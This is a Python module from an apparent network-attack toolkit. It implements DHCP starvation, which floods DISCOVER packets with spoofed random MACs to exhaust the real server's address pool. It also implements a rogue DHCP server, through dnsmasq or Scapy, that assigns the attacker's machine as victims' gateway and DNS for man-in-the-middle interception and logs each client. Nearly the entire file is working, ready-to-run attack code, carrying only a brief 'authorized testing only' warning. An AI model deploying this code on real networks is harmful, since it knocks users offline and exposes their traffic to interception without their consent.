"""
NetRecon — DHCP Starvation & Rogue DHCP Server
Implements two attack phases:
  1. DHCP Starvation — exhaust the real DHCP server's address pool
  2. Rogue DHCP Server — answer client requests with attacker-controlled config

How it works (simple explanation)
-----------------------------------
When a device joins a network it broadcasts "DHCPDISCOVER" to ask for an IP.
The DHCP server replies with an offer and assigns an IP from its pool.

PHASE 1 — Starvation:
  We rapidly send thousands of DHCPDISCOVER packets, each with a DIFFERENT
  random fake MAC address. The server allocates an IP for each one, exhausting
  its pool (e.g. /24 = 254 IPs). Legitimate clients can no longer get IPs.

PHASE 2 — Rogue Server:
  After starvation, we run our own DHCP server. When a client broadcasts
  DHCPDISCOVER, WE respond first (faster than the overwhelmed real server).
  We assign them an IP but set OUR machine as their gateway and DNS server.
  Now ALL their traffic routes through us — a full MITM with no ARP needed.

⚠  Authorized testing only. DHCP attacks cause network outages.
"""

from __future__ import annotations

import atexit
import random
import socket
import subprocess
import threading
import time
from pathlib import Path
from typing import Optional, Callable


# ─────────────────────────────────────────────────────────────────────────────
# DHCP Starver
# ─────────────────────────────────────────────────────────────────────────────

class DHCPStarver:
    """Exhausts the DHCP server's IP pool via fake DISCOVER floods.

    Sends DHCPDISCOVER packets with random source MACs. Each one causes
    the server to reserve an IP, eventually filling the entire pool.

    Usage::

        starver = DHCPStarver(interface="eth0", count=300, rate=50)
        starver.start()
        starver.wait()   # blocks until starvation burst completes

    Args:
        interface:  Network interface.
        count:      Number of fake DISCOVER packets to send.
        rate:       Packets per second (default 50).
        on_sent:    Callback fired after each packet: ``on_sent(n_sent)``.
    """

    def __init__(
        self,
        interface: str = "eth0",
        count:     int = 500,
        rate:      int = 50,
        on_sent:   Optional[Callable[[int], None]] = None,
    ):
        self.interface = interface
        self.count     = count
        self.rate      = rate
        self.on_sent   = on_sent

        self._sent      = 0
        self._running   = False
        self._thread:   Optional[threading.Thread] = None

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin sending DHCP DISCOVER flood in background thread."""
        self._running = True
        self._thread = threading.Thread(
            target=self._loop, daemon=True, name="dhcp-starver"
        )
        self._thread.start()

    def start_starvation(self) -> None:
        """Compatibility wrapper for the module-06 plan API."""
        self.start()

    def stop(self) -> None:
        self._running = False
        if self._thread and self._thread.is_alive():
            self._thread.join(timeout=5)

    def wait(self, timeout: float = 120) -> None:
        """Wait for the starvation burst to complete."""
        if self._thread:
            self._thread.join(timeout=timeout)

    def is_running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    @property
    def packets_sent(self) -> int:
        return self._sent

    # ── Internal ──────────────────────────────────────────────────────────────

    def _loop(self) -> None:
        try:
            from scapy.all import (
                Ether, IP, UDP, BOOTP, DHCP, RandMAC, sendp,
            )
        except ImportError:
            return

        delay = 1.0 / max(1, self.rate)

        for i in range(self.count):
            if not self._running:
                break
            try:
                fake_mac_str = str(RandMAC())
                fake_mac_bytes = bytes.fromhex(fake_mac_str.replace(":", ""))
                xid = random.randint(1, 0xFFFFFFFF)

                pkt = (
                    Ether(src=fake_mac_str, dst="ff:ff:ff:ff:ff:ff")
                    / IP(src="0.0.0.0", dst="255.255.255.255")
                    / UDP(sport=68, dport=67)
                    / BOOTP(
                        chaddr=fake_mac_bytes.ljust(16, b"\x00"),
                        xid=xid,
                        flags=0x8000,   # broadcast flag
                    )
                    / DHCP(options=[
                        ("message-type", "discover"),
                        ("hostname", "STARVE-%04X" % (xid & 0xFFFF)),
                        "end",
                    ])
                )
                sendp(pkt, iface=self.interface, verbose=False)
                self._sent += 1
                if self.on_sent:
                    try:
                        self.on_sent(self._sent)
                    except Exception:
                        pass
                time.sleep(delay)
            except Exception:
                time.sleep(delay)


# ─────────────────────────────────────────────────────────────────────────────
# Rogue DHCP Server
# ─────────────────────────────────────────────────────────────────────────────

_ROGUE_DNSMASQ_CONF = Path("/tmp/netrecon_rogue_dhcp.conf")

# Default: assign 192.168.50.x range
_DEFAULT_LEASE_START = "192.168.50.10"
_DEFAULT_LEASE_END   = "192.168.50.200"
_DEFAULT_GATEWAY     = "192.168.50.1"
_DEFAULT_DNS         = "192.168.50.1"


class DHCPRogueServer:
    """Rogue DHCP server — assigns IPs with attacker as gateway and DNS.

    Run after ``DHCPStarver`` exhausts the real server's pool.  New
    clients will receive an offer from THIS server first, routing all
    their traffic through the attacker machine.

    Uses ``dnsmasq`` for reliability (pure-Scapy fallback if missing).

    Usage::

        rogue = DHCPRogueServer(
            interface="eth0",
            gateway="192.168.50.1",
            dns="192.168.50.1",
            lease_start="192.168.50.10",
            lease_end="192.168.50.200",
        )
        rogue.start()
        # ... monitor clients ...
        rogue.stop()

    Args:
        interface:   Network interface to bind to.
        gateway:     IP to set as default gateway for clients.
        dns:         IP to set as DNS server for clients.
        lease_start: First IP in the pool to offer.
        lease_end:   Last IP in the pool.
        lease_time:  DHCP lease duration in minutes (default 2).
        on_client:   Callback: ``on_client({"mac": ..., "ip": ...})``.
    """

    def __init__(
        self,
        interface:   str = "eth0",
        gateway:     str = _DEFAULT_GATEWAY,
        dns:         str = _DEFAULT_DNS,
        lease_start: str = _DEFAULT_LEASE_START,
        lease_end:   str = _DEFAULT_LEASE_END,
        lease_time:  int = 2,
        on_client:   Optional[Callable[[dict], None]] = None,
    ):
        self.interface   = interface
        self.gateway     = gateway
        self.dns         = dns
        self.lease_start = lease_start
        self.lease_end   = lease_end
        self.lease_time  = lease_time
        self.on_client   = on_client

        self._proc: Optional[subprocess.Popen] = None
        self._running = False
        self._clients: list[dict] = []
        self._monitor_thread: Optional[threading.Thread] = None

        atexit.register(self.stop)

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Launch the rogue DHCP server (dnsmasq preferred)."""
        self._running = True
        self._write_dnsmasq_conf()
        self._start_dnsmasq()
        self._monitor_thread = threading.Thread(
            target=self._monitor_output, daemon=True, name="rogue-dhcp"
        )
        self._monitor_thread.start()

    def stop(self) -> None:
        """Terminate the DHCP server."""
        self._running = False
        if self._proc and self._proc.poll() is None:
            self._proc.terminate()
            try:
                self._proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                self._proc.kill()
        _ROGUE_DNSMASQ_CONF.unlink(missing_ok=True)

    def is_running(self) -> bool:
        return bool(self._running and self._proc and self._proc.poll() is None)

    @property
    def clients(self) -> list[dict]:
        return list(self._clients)

    # ── Internal ──────────────────────────────────────────────────────────────

    def _write_dnsmasq_conf(self) -> None:
        conf = (
            f"interface={self.interface}\n"
            f"dhcp-range={self.lease_start},{self.lease_end},"
            f"255.255.255.0,{self.lease_time}m\n"
            f"dhcp-option=3,{self.gateway}\n"
            f"dhcp-option=6,{self.dns}\n"
            "server=8.8.8.8\n"
            "log-dhcp\n"
            "no-daemon\n"
        )
        _ROGUE_DNSMASQ_CONF.write_text(conf)

    def _start_dnsmasq(self) -> None:
        try:
            self._proc = subprocess.Popen(
                ["dnsmasq", "-C", str(_ROGUE_DNSMASQ_CONF)],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True, bufsize=1,
            )
        except FileNotFoundError:
            # Fallback: pure-Scapy rogue DHCP server
            self._proc = None
            threading.Thread(
                target=self._scapy_rogue_server,
                daemon=True, name="scapy-rogue-dhcp"
            ).start()

    def _monitor_output(self) -> None:
        """Parse dnsmasq output for new DHCP leases."""
        import re as _re
        if not self._proc:
            return
        for line in self._proc.stdout:
            line = line.strip()
            # dnsmasq: "DHCPACK(eth0) 192.168.50.15 aa:bb:cc:dd:ee:ff hostname"
            m = _re.match(
                r".*DHCPACK[^\s]*\s+([\d.]+)\s+([\da-fA-F:]{17})\s*(\S*)",
                line
            )
            if m:
                client = {
                    "ip":       m.group(1),
                    "mac":      m.group(2).upper(),
                    "hostname": m.group(3) or "?",
                    "time":     time.strftime("%H:%M:%S"),
                }
                self._clients.append(client)
                if self.on_client:
                    try:
                        self.on_client(client)
                    except Exception:
                        pass
            if not self._running:
                break

    def _scapy_rogue_server(self) -> None:
        """Minimal Scapy-based DHCP server for when dnsmasq is unavailable."""
        try:
            from scapy.all import (
                Ether, IP, UDP, BOOTP, DHCP, sniff, sendp, RandMAC,
            )
        except ImportError:
            return

        import ipaddress
        pool_start = int(ipaddress.ip_address(self.lease_start))
        pool_end   = int(ipaddress.ip_address(self.lease_end))
        pool       = iter(range(pool_start, pool_end + 1))
        leases: dict[str, str] = {}  # mac → ip

        def _handle(pkt):
            if not (pkt.haslayer(DHCP) and pkt.haslayer(BOOTP)):
                return
            msg_type = None
            for opt in pkt[DHCP].options:
                if isinstance(opt, tuple) and opt[0] == "message-type":
                    msg_type = opt[1]
                    break
            if msg_type not in (1, 3):  # DISCOVER or REQUEST
                return

            mac = pkt[Ether].src
            if mac in leases:
                offered_ip = leases[mac]
            else:
                try:
                    offered_ip = str(ipaddress.ip_address(next(pool)))
                    leases[mac] = offered_ip
                except StopIteration:
                    return   # pool exhausted

            resp_type = "offer" if msg_type == 1 else "ack"

            resp = (
                Ether(src=pkt[Ether].dst, dst=mac)
                / IP(src=self.gateway, dst=offered_ip)
                / UDP(sport=67, dport=68)
                / BOOTP(
                    op=2, yiaddr=offered_ip, siaddr=self.gateway,
                    chaddr=pkt[BOOTP].chaddr, xid=pkt[BOOTP].xid,
                )
                / DHCP(options=[
                    ("message-type", resp_type),
                    ("server_id",    self.gateway),
                    ("lease_time",   self.lease_time * 60),
                    ("router",       self.gateway),
                    ("name_server",  self.dns),
                    ("subnet_mask",  "255.255.255.0"),
                    "end",
                ])
            )
            sendp(resp, iface=self.interface, verbose=False)

            if msg_type == 3:  # REQUEST → ACK
                client = {
                    "ip": offered_ip, "mac": mac.upper(),
                    "hostname": "?", "time": time.strftime("%H:%M:%S"),
                }
                self._clients.append(client)
                if self.on_client:
                    try:
                        self.on_client(client)
                    except Exception:
                        pass

        sniff(
            iface=self.interface,
            filter="udp and (port 67 or port 68)",
            prn=_handle,
            store=False,
            stop_filter=lambda _: not self._running,
        )


# Backward-compatible spelling from the original task checklist.
DHCPRoguServer = DHCPRogueServer
